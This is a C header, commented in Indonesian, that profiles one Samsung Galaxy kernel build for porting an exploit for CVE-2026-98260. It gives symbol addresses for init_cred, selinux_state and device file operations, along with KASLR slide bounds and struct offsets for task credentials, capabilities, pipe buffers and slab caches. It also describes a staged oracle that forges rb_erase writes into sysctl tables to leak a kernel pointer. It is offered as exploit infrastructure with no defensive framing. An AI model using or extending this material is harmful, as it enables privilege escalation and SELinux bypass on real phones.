/* a55x (SM-A556E, A556EXXUIEZJ1, kernel 6.1.162-android14-11) profile
 * untuk port CVE-2026-98260 (referensi layout/offset).
 *
 * Semua alamat = KIMAGE_TEXT_BASE + offset, dari kernel OSS/Kleaf yang
 * dibangun dari reference/a556e_defconfig (target
 * //projects/s5e8845:s5e8845_user_dist):
 *   reference/a556e-System.map.symbols
 *   reference/a556e_defconfig
 *
 * Offset struct = BTF build tersebut (bits_offset/8).  Image retail
 * A556EXXUIEZJ1 dapat berbeda +0x40 pada beberapa data symbol; offsets.h
 * memakai nilai retail secara default dan A556_OSS_KERNEL untuk build ini.
 * JANGAN pakai nilai blazer (6.6.118) atau build OSS SM-A556B.
 */
#pragma once
#include <stdint.h>

/* ------------------------------------------------------------------ */
/* image / VA layout (VA_BITS=39, 4K pages)                            */
/* ------------------------------------------------------------------ */
#define A55X_KIMAGE_TEXT_BASE     UINT64_C(0xffffffc008000000)
#define A55X_MODULES_VADDR        UINT64_C(0xffffffc000000000)
#define A55X_MODULES_VSIZE        UINT64_C(0x08000000)   /* SZ_128M */
#define A55X_MODULES_END          UINT64_C(0xffffffc080000000)
#define A55X_PAGE_OFFSET          UINT64_C(0xffffff8000000000)
#define A55X_PAGE_END             UINT64_C(0xffffffc000000000)
#define A55X_DIRECT_MAP_BASE      UINT64_C(0xffffff8000000000)
#define A55X_DIRECT_MAP_END       UINT64_C(0xffffffc000000000)
#define A55X_VMEMMAP_START        UINT64_C(0xfffffffe00000000)
#define A55X_P0_PHYS_OFFSET       UINT64_C(0x80000000)
#define A55X_STRUCT_PAGE_SIZE     0x40

/* KASLR: kaslr_early_init() = BIT(VA_BITS_MIN-3) + (seed & GENMASK(36,0)),
 * lalu head.S bic #SZ_2M-1  ->  2 MB aligned. VA_BITS_MIN=39. */
#define A55X_KASLR_SLIDE_MIN      UINT64_C(0x1000000000)
#define A55X_KASLR_SLIDE_END      UINT64_C(0x3000000000)
#define A55X_KASLR_ALIGN          UINT64_C(0x200000)

/* ------------------------------------------------------------------ */
/* LINK_* (symbol addresses, device image)                             */
/* ------------------------------------------------------------------ */
#define LINK_IMAGE_BASE           A55X_KIMAGE_TEXT_BASE
#define LINK_INIT_TASK            UINT64_C(0xffffffc00a2df500)
#define LINK_INIT_CRED            UINT64_C(0xffffffc0097d7018)
#define LINK_MISC_LIST            UINT64_C(0xffffffc00a41e870)
#define LINK_SYSCTL_BOOTID        UINT64_C(0xffffffc00a6b0558)
#define LINK_RANDOM_TABLE         UINT64_C(0xffffffc00a41e670)
#define LINK_SYSCTL_POOLSIZE      UINT64_C(0xffffffc00a41e830)
#define LINK_UHID_MISC            UINT64_C(0xffffffc00a45dc10)
#define LINK_UHID_FOPS            UINT64_C(0xffffffc0093bcac8)
#define LINK_ASHMEM_IOCTL         UINT64_C(0xffffffc008d31918)
#define LINK_ASHMEM_MMAP          UINT64_C(0xffffffc008d322a8)
#define LINK_ASHMEM_OPEN          UINT64_C(0xffffffc008d324c8)
#define LINK_ASHMEM_RELEASE       UINT64_C(0xffffffc008d32550)
#define LINK_CONFIGFS_READ_ITER   UINT64_C(0xffffffc00846d71c)
#define LINK_CONFIGFS_BIN_WRITE_ITER UINT64_C(0xffffffc00846dc4c)
#define LINK_MEMSTART_ADDR        UINT64_C(0xffffffc009795320)
#define LINK_KIMAGE_VOFFSET       UINT64_C(0xffffffc0097953c8)
#define LINK_MODULE_ALLOC_BASE    UINT64_C(0xffffffc009795318)
#define LINK_KMALLOC_CACHES       UINT64_C(0xffffffc009795618)
#define LINK_ANON_PIPE_BUF_OPS    UINT64_C(0xffffffc00920d1d0)
#define LINK_SELINUX_BLOB_SIZES   UINT64_C(0xffffffc0097961e8)
#define LINK_SELINUX_STATE        UINT64_C(0xffffffc00a5c9318)
#define LINK_SDATA                UINT64_C(0xffffffc00a2c0000)
#define LINK_END                  UINT64_C(0xffffffc00a7a0000)
#define LINK_SYSTEM_UNBOUND_WQ    UINT64_C(0xffffffc00a2cac60)
#define LINK_NFULNL_LOGGER        UINT64_C(0xffffffc00a2d27e0)
#define LINK_ROOT_TASK_GROUP      UINT64_C(0xffffffc00a4f4d40)
#define LINK_POSIX_TIMERS_CACHE   UINT64_C(0xffffffc00a51a460)

/* ------------------------------------------------------------------ */
/* struct sizes / offsets (device BTF)                                 */
/* ------------------------------------------------------------------ */
#define A55X_SZ_TASK_STRUCT       0x12c0
#define A55X_TASK_USAGE           0x40
#define A55X_TASK_PRIO            0x84
#define A55X_TASK_NORMAL_PRIO     0x8c
#define A55X_TASK_SCHED_TASK_GROUP 0x348
#define A55X_TASK_TASKS           0x550
#define A55X_TASK_MM              0x5a0
#define A55X_TASK_PID             0x630
#define A55X_TASK_TGID            0x634
#define A55X_TASK_GROUP_LEADER    0x670
#define A55X_TASK_COMM            0x848
#define A55X_TASK_SIGHAND         0x898
#define A55X_TASK_SIGNAL          0x890
#define A55X_TASK_REAL_CRED       0x830
#define A55X_TASK_CRED            0x838
#define A55X_TASK_FILES           0x878
#define A55X_TASK_FS              0x870
#define A55X_TASK_NSPROXY         0x888
#define A55X_TASK_PI_LOCK         0x924
#define A55X_TASK_PI_WAITERS      0x938
#define A55X_TASK_PI_TOP_TASK     0x948
#define A55X_TASK_PI_BLOCKED_ON   0x950

#define A55X_SZ_CRED              0xb0
#define A55X_CRED_UID             0x4
#define A55X_CRED_SECUREBITS      0x24
#define A55X_CRED_CAP_INHERITABLE 0x28
#define A55X_CRED_CAP_PERMITTED   0x30
#define A55X_CRED_CAP_EFFECTIVE   0x38
#define A55X_CRED_CAP_BSET        0x40
#define A55X_CRED_CAP_AMBIENT     0x48
#define A55X_CRED_SECURITY        0x78
#define A55X_CRED_USER            0x80
#define A55X_CRED_USER_NS         0x88
#define A55X_CRED_UCOUNTS         0x90
#define A55X_CRED_GROUP_INFO      0x98

#define A55X_SZ_MISCDEVICE        0x50
#define A55X_MISC_FOPS            0x10
#define A55X_MISC_LIST            0x18

#define A55X_SZ_FILE_OPERATIONS   0x110
#define A55X_FOPS_READ_ITER       0x20
#define A55X_FOPS_WRITE_ITER      0x28
#define A55X_FOPS_UNLOCKED_IOCTL  0x50
#define A55X_FOPS_COMPAT_IOCTL    0x58
#define A55X_FOPS_MMAP            0x60
#define A55X_FOPS_OPEN            0x70
#define A55X_FOPS_RELEASE         0x80
#define A55X_FOPS_SPLICE_READ     0xc8
#define A55X_FOPS_SHOW_FDINFO     0xe0

#define A55X_SZ_CONFIGFS_BUFFER   0x80
#define A55X_CFG_PAGE             0x10
#define A55X_CFG_NEEDS_READ_FILL  0x50
#define A55X_CFG_BIN_BUFFER       0x58
#define A55X_CFG_BIN_BUFFER_SIZE  0x60
#define A55X_CFG_CB_MAX_SIZE      0x64

#define A55X_SZ_PIPE_BUFFER       0x28
#define A55X_PIPE_PAGE            0x0
#define A55X_PIPE_OFFSET          0x8
#define A55X_PIPE_LEN             0xc
#define A55X_PIPE_OPS             0x10
#define A55X_PIPE_FLAGS           0x18
#define A55X_PIPE_PRIVATE         0x20

#define A55X_SZ_PIPE_INODE_INFO   0xb8
#define A55X_PIPE_BUFS            0xa8
#define A55X_PIPE_HEAD            0x60
#define A55X_PIPE_TAIL            0x64
#define A55X_PIPE_MAX_USAGE       0x68
#define A55X_PIPE_NR_ACCOUNTED    0x70
#define A55X_PIPE_USER            0xb0

#define A55X_SZ_K_ITIMER          0x108
#define A55X_KITIMER_IT           0x78
#define A55X_SZ_CPU_TIMER         0x50
#define A55X_CPU_TIMER_NODE       0x0
#define A55X_SZ_TIMERQUEUE_NODE   0x20
#define A55X_TIMERQUEUE_EXPIRES   0x18

#define A55X_SZ_POSIX_CPUTIMERS   0x50
#define A55X_SZ_CPU_ITIMER        0x10
#define A55X_CPU_ITIMER_EXPIRES   0x0
#define A55X_CPU_ITIMER_INCR      0x8

#define A55X_SZ_MM_STRUCT         0x3c0
#define A55X_MM_CPU_BITMAP        0x3c0
#define A55X_MM_PGD               0x38
#define A55X_MM_MMAP_LOCK         0x60
#define A55X_MM_MMLIST            0xa0
#define A55X_MM_OWNER             0x338
#define A55X_MM_USER_NS           0x340

#define A55X_SZ_KMEM_CACHE        0x100
#define A55X_KC_NAME              0x60
#define A55X_KC_LIST              0x68
#define A55X_KC_NODE              0xf8
#define A55X_SZ_KMEM_CACHE_CPU    0x20
#define A55X_KCC_FREELIST         0x0
#define A55X_KCC_SLAB             0x10
#define A55X_KCC_PARTIAL          0x18

#define A55X_SZ_PAGE              0x40
#define A55X_PAGE_FLAGS           0x0
#define A55X_PAGE_MAPPING         0x8
#define A55X_PAGE_INDEX           0xc
#define A55X_PAGE_PRIVATE         0x10
#define A55X_PAGE_COMPOUND_HEAD   0x8
#define A55X_PAGE_SLAB_CACHE      0x18      /* struct slab overlay (mm/slab.h) */
#define A55X_PAGE_PAGE_TYPE       0x180
#define A55X_PAGE_MAPCOUNT        0x180
#define A55X_PAGE_REFCOUNT        0x28
#define A55X_PAGE_MEMCG_DATA      0x20
#define A55X_PG_SLAB              9
#define A55X_PG_HEAD              16

#define A55X_SZ_CTL_TABLE         0x40
#define A55X_CTL_DATA             0x8
#define A55X_CTL_PROCNAME         0x0

#define A55X_SZ_SELINUX_STATE     0x88
#define A55X_SELINUX_ENFORCING    0x0

#define A55X_SZ_SIGNAL_STRUCT     0x468
#define A55X_SIG_POSIX_TIMERS     0x88
#define A55X_SIG_CPUTIMER         0x108
#define A55X_SIG_POSIX_CPUTIMERS  0x120
#define A55X_SZ_SIGHAND_STRUCT    0x820
#define A55X_SIGHAND_ACTION       0x20

/* ------------------------------------------------------------------ */
/* slab / kmalloc geometry                                             */
/* ------------------------------------------------------------------ */
#define A55X_KMALLOC_SHIFT_HIGH   13          /* PAGE_SHIFT+1 */
#define A55X_KMALLOC_SHIFT_LOW    3           /* ilog2(ARCH_KMALLOC_MINALIGN=8) */
#define A55X_NR_KMALLOC_TYPES     3           /* NORMAL=0, CGROUP=1, RECLAIM=2 */
#define A55X_KMALLOC_CGROUP       1
#define A55X_KMALLOC_BUCKETS      (A55X_KMALLOC_SHIFT_HIGH + 1)   /* 14 */
#define A55X_KMALLOC_8K_INDEX     13          /* __kmalloc_index(8192) */
#define A55X_KMALLOC_CG8K_SLOT_OFF \
    ((A55X_KMALLOC_CGROUP * A55X_KMALLOC_BUCKETS + A55X_KMALLOC_8K_INDEX) * 8)  /* 0xd8 */
#define A55X_MALLOC_CG8K_SLOT_OFF A55X_KMALLOC_CG8K_SLOT_OFF

#define A55X_MM_OBJECT_BYTES      0x400       /* mm_struct kmalloc bucket */
#define A55X_MM_SLAB_BYTES        0x8000      /* order 3 */
#define A55X_CC_OBJECTS_PER_SLAB  32
#define A55X_ORDER1_SIZE          0x2000      /* k_itimer/posix_timers_cache */

/* ------------------------------------------------------------------ */
/* race / oracle                                                       */
/* ------------------------------------------------------------------ */
#define A55X_UHID_PATH            "/dev/uhid"
#define A55X_UHID_MINOR           239
#define A55X_CPUCLOCK_SCHED       2
#define A55X_NEBUSEC_MAGIC        UINT64_C(0x6e6562757365635f)

/* oracle stage0 a55x (ganti LINK_CYCLE_C/D blazer):
 *   forged_parent = direct_alias(&random_table[4])        (ctl_table entry)
 *   forged_child  = direct_alias(&random_table[0])        (ctl_table entry)
 * tulis rb_erase:  *(forged_parent + 8) = forged_child    -> random_table[4].data
 *                   *(forged_child)      = forged_parent  -> random_table[0].procname
 * boot_id membaca dari random_table[0]: qword0 = procname (= forged_parent),
 * qword1 = random_table[0].data = &sysctl_poolsize = LINK_SYSCTL_POOLSIZE + slide.
 * restore: random_table[4].data = LINK_SYSCTL_BOOTID + slide;
 *          random_table[0].procname = baseline.
 */
#define A55X_CTL_RANDOM_TABLE_BOOTID_OFF   0x100   /* &random_table[4] */
#define A55X_CTL_RANDOM_TABLE_FIRST_OFF    0x0     /* &random_table[0] */
#define A55X_SLIDE_LINK                    LINK_SYSCTL_POOLSIZE
